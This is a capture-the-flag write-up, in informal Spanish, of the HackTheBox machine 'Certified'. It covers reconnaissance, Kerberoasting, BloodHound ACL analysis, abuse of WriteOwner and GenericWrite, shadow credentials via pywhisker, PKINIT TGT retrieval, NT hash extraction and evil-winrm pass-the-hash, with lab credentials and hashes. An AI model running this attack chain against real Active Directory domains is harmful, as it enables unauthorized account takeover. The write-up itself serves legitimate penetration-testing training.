---
hidden: true
icon: microsoft
---

# Certified

{% embed url="https://app.hackthebox.com/machines/Certified" %}

{% hint style="warning" %}
**Skills:**

*
{% endhint %}

As is common in real life Windows pentests, you will start the Certified box with credentials for the following account: judith.mader / judith09

## Reconnaissance

espace de travail

{% code overflow="wrap" %}
```bash
ping -c 1 10.129.231.186

mkdir {nmap,content,scripts,exploit}
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2081).png" alt=""><figcaption></figcaption></figure>

vamos a escanear con nmap

{% code overflow="wrap" %}
```bash
nmap -p- --open -sS -Pn --min-rate 5000 -vvv 10.129.231.186 -oG allPorts
```
{% endcode %}

hay todos estos ports

> 53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49693,49694,49697,49724,49733,49776

escnaemos versiones

{% code overflow="wrap" %}
```bash
nmap -sCV -p53,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49693,49694,49697,49724,49733,49776 10.129.231.186 -oN targeted
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2083).png" alt=""><figcaption></figcaption></figure>

vamos a añadir el host a etc hosts

{% code overflow="wrap" %}
```bash
echo '10.129.231.186 DC01.certified.htb certified.htb' >> /etc/hosts
```
{% endcode %}

vamos a enumerar todos los usuarios &#x20;

{% code overflow="wrap" %}
```bash
rpcclient -U 'judith.mader%judith09' 10.129.231.186 -c 'enumdomusers' | grep -oP '\[.*?\]' | grep -v 0x |tr -d '[]' 
```
{% endcode %}

tenemos estos

> Administrator\
> Guest\
> krbtgt\
> judith.mader\
> management\_svc\
> ca\_operator\
> alexander.huges\
> harry.wilson\
> gregory.cameron

<figure><img src="../../.gitbook/assets/image (2086).png" alt=""><figcaption></figcaption></figure>

vamos a ver si alguna cuenta es rep roasteable y vemos que si&#x20;

{% code overflow="wrap" %}
```bash
GetUserSPNs.py -dc-ip 10.129.231.186 certified.htb/judith.mader:judith09 -request
```
{% endcode %}

el usuario management\_svc

<figure><img src="../../.gitbook/assets/image (2087).png" alt=""><figcaption></figcaption></figure>

crackeamos la password&#x20;

{% code overflow="wrap" %}
```bash
john --wordlist=`fzf-wordlists` hash
```
{% endcode %}

yno encuentra nada&#x20;

<figure><img src="../../.gitbook/assets/image (2088).png" alt=""><figcaption></figcaption></figure>

vamos a enumerar ldap

{% code overflow="wrap" %}
```bash
ldapsearch -H ldap://10.129.231.186 -D "judith.mader@certified.htb" -w "judith09" -b "DC=certified,DC=htb" > ldap.txt
```
{% endcode %}

pero no hay nada tmapoco

vamos a enumerarocn bloodhoudn

{% code overflow="wrap" %}
```bash
bloodhound-python -u 'judith.mader' -p 'judith09' -d certified.htb -dc DC01.certified.htb -ns 10.129.231.186 -c All --zip 
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2072).png" alt=""><figcaption></figcaption></figure>

y vamos a upload las datas en bloodgound y vemos que nuestro usuario puede writeowner el grupo maangement&#x20;

y este a la vez puede generic write al usuerio maangeemtn svc

<figure><img src="../../.gitbook/assets/image (2075).png" alt=""><figcaption></figcaption></figure>

el permiso writeowner permite modfiicar el prpietario de un objeto en este caso del grupo manager vamos a explotarlo

{% code overflow="wrap" %}
```bash
owneredit.py -action write -new-owner 'judith.mader' -target 'MANAGEMENT' 'certified.htb'/'judith.mader':'judith09'
```
{% endcode %}

me response que ownerd si d cmabiado

<figure><img src="../../.gitbook/assets/image (2076).png" alt=""><figcaption></figcaption></figure>

ahora vamos a modiffybg nthe righ

{% code overflow="wrap" %}
```bash
dacledit.py -action 'write' -rights 'WriteMembers' -principal 'judith.mader' -target-dn 'CN=MANAGEMENT,CN=Users,DC=certified,DC=htb' 'certified.htb'/'judith.mader':'judith09'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2077).png" alt=""><figcaption></figcaption></figure>

ahora vamos a añdir al grupo

{% code overflow="wrap" %}
```bash
net rpc group addmem "MANAGEMENT" "judith.mader" -U "certified.htb"/"judith.mader"%"judith09" -S "10.129.231.186"
```
{% endcode %}

y verificamos con rpclient si se ha añadido

{% code overflow="wrap" %}
```bash
rpcclient -U 'judith.mader%judith09' 10.129.231.186 -c 'samlookuprids domain 0x450'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2078).png" alt=""><figcaption></figcaption></figure>

ahora que ya formamos parte de este grupo vamos a generic write el usuario maanger svc

{% code overflow="wrap" %}
```bash
pywhisker -d "certified.htb" -u "judith.mader" -p "judith09" --target "management_svc" --action "add"
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2079).png" alt=""><figcaption></figcaption></figure>

nos crea los arcgioc cert pem pfx y priv pem y ahora usaremso pkinittools para conseguir un tgt para eso usaremos la herramienta dicha&#x20;

{% embed url="https://github.com/dirkjanm/PKINITtools" %}

{% code overflow="wrap" %}
```bash
gettgtpkinit.py -cert-pfx 'Df6Cm31o.pfx' -pfx-pass 'Hg3ngBUO3opA3d1buYVr' "certified.htb"/'management_svc' 'management_TGT.ccache'
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2080).png" alt=""><figcaption></figcaption></figure>

lo vamos aguardar como vaiable nos guardamos este vlaor para depsues 989fc67d81adf4a817e7c5d78f1071fe584a5cae994e33dea5d638a4bfec70ab

pero antes cargmaos el TGT .ccache

{% code overflow="wrap" %}
```bash
export KRB5CCNAME=./management_TGT.ccache
```
{% endcode %}

y executamos el comando&#x20;

{% code overflow="wrap" %}
```bash
getnthash.py -key 51fa94307df0ec95f047959c18ad9bb8d559bb3979e3c8ea940847fdaa3a750c -dc-ip 10.129.231.186 certified.htb/management_svc
```
{% endcode %}

tenemos el hash del usuario

{% code overflow="wrap" %}
```bash
a091c1832bcdd4677c28b5a6a1295584
```
{% endcode %}

<figure><img src="../../.gitbook/assets/image (2094).png" alt=""><figcaption></figcaption></figure>

vamos a conectanos&#x20;

{% code overflow="wrap" %}
```bash
evil-winrm -i 10.129.231.186 -u 'management_svc' -H a091c1832bcdd4677c28b5a6a1295584
```
{% endcode %}

tenemos la flag

<figure><img src="../../.gitbook/assets/image (2098).png" alt=""><figcaption></figcaption></figure>
